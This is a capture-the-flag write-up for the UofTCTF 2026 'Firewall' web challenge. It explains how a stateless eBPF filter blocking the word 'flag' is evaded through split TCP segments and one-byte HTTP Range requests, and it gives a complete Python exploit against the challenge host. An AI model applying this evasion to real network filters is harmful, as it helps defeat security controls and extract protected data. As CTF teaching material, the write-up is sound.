# [Firewall] - Write-up

---
**Catégorie :** Web
**Link :** https://github.com/UofTCTF/uoftctf-2026-chals-public/tree/main/firewall

---

<br>

## Introduction
```
Free flag at /flag.html
```

<br>

## Overview
The goal of this web challenge was to bypass an eBPF-based network firewall that filters TCP traffic for the keyword "flag" and the character '%'.

<br>

## Analysis

The firewall is implemented as an eBPF program (firewall.c) attached to both ingress and egress TC (Traffic Control) hooks. Key observations:

```C
#define KW_LEN 4
static const char blocked_kw[KW_LEN] = "flag";
static const char blocked_char = '%';

__u32 __always_inline has_blocked_kw(struct __sk_buff *skb, __u32 off, __u32 len)
{
    // Cannot match when length is shorter than KW_LEN
    if (len < KW_LEN) {
        return 0;
    }
    // ... pattern matching logic
}
```

<br>

Critical Vulnerability
The firewall examines each TCP packet individually. If a packet has length < 4 bytes, it cannot possibly contain the string "flag" and "%" and will pass through unchecked.


This creates an exploitable weakness:
- Packets smaller than 4 bytes are automatically allowed
- The firewall has no state tracking across packets
- No reassembly or stream inspection is performed

<br>

## Exploitation

The vulnerability lies in the stateless nature of the eBPF filter, which inspects packets individually rather than reassembling the stream. I bypassed the filter by splitting the forbidden keyword across multiple TCP segments and used HTTP Range requests to exfiltrate the flag byte-by-byte.

To succeed, we must bypass the filter twice:

- **Ingress (Request)**: We need to ask for flag.html without the packet containing the word "flag".

- **Egress (Response)**: The server's response will contain the word "flag" (either in the filename or the content), which will trigger the egress filter and drop the packet.

<br>

#### Ingress Bypass: TCP Splitting
By sending the string GET /fl in one send() call and ag.html in another with a small delay, the TCP stack generates two distinct segments.

Packet 1: GET /fl -> (Firewall: OK)

Packet 2: ag.html... -> (Firewall: OK)

<br>

#### Egress Bypass: HTTP Range Requests
If we request the whole file, the server returns the flag, which the firewall will block immediately.
To bypass this, we use the Range: bytes=x-x HTTP header. This forces the server to send only one byte at a time. Since a single byte cannot contain the 4-character string flag, the egress filter never triggers.

<br>

## Final Exploit

```Python
import socket
import time

TARGET_IP = "35.227.38.232"
TARGET_PORT = 5000

def get_byte_perfect(offset):
    # Retry loop for each specific byte
    attempts = 0
    while attempts < 5:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(2)
            s.connect((TARGET_IP, TARGET_PORT))
            
            # 1. Ingress Bypass (Split the word 'flag' in the request)
            s.send(b"GET /fl")
            time.sleep(0.05) # Small delay to ensure two separate packets
            
            # 2. Egress Bypass (Request only 1 byte to hide 'flag' from the exit filter)
            request = (f"ag.html HTTP/1.1\r\n"
                       f"Host: {TARGET_IP}\r\n"
                       f"Range: bytes={offset}-{offset}\r\n"
                       f"Connection: close\r\n\r\n")
            s.send(request.encode())
            
            # Receive response
            response = b""
            while True:
                data = s.recv(4096)
                if not data: break
                response += data
            s.close()

            # Parse body (the part after \r\n\r\n)
            if b"\r\n\r\n" in response:
                char = response.split(b"\r\n\r\n")[1]
                if len(char) > 0:
                    return char.decode(errors='ignore')
            
            # If we got headers but no body, it might be a firewall reset
            attempts += 1
            time.sleep(0.1) 
        except Exception:
            attempts += 1
            time.sleep(0.2)
            
    return "?" # Indicates a hard failure after 5 retries

# Content-length was 213, let's grab a bit more just in case
full_flag_page = []
print("[*] Starting high-precision reassembly...")

for i in range(215):
    char = get_byte_perfect(i)
    full_flag_page.append(char)
    # Print progress to screen
    print(f"\rByte {i:03}: {''.join(full_flag_page)}", end="")
    # A small global delay to prevent server-side rate limiting
    time.sleep(0.02)

print("\n\n--- FINAL VERIFIED OUTPUT ---")
print("".join(full_flag_page))
```

:tada:

:triangular_flag_on_post:Flag: uoftctf{f1rew4l1_Is_nOT_par7icu11rLy_R0bust_I_bl4m3_3bpf}:triangular_flag_on_post:
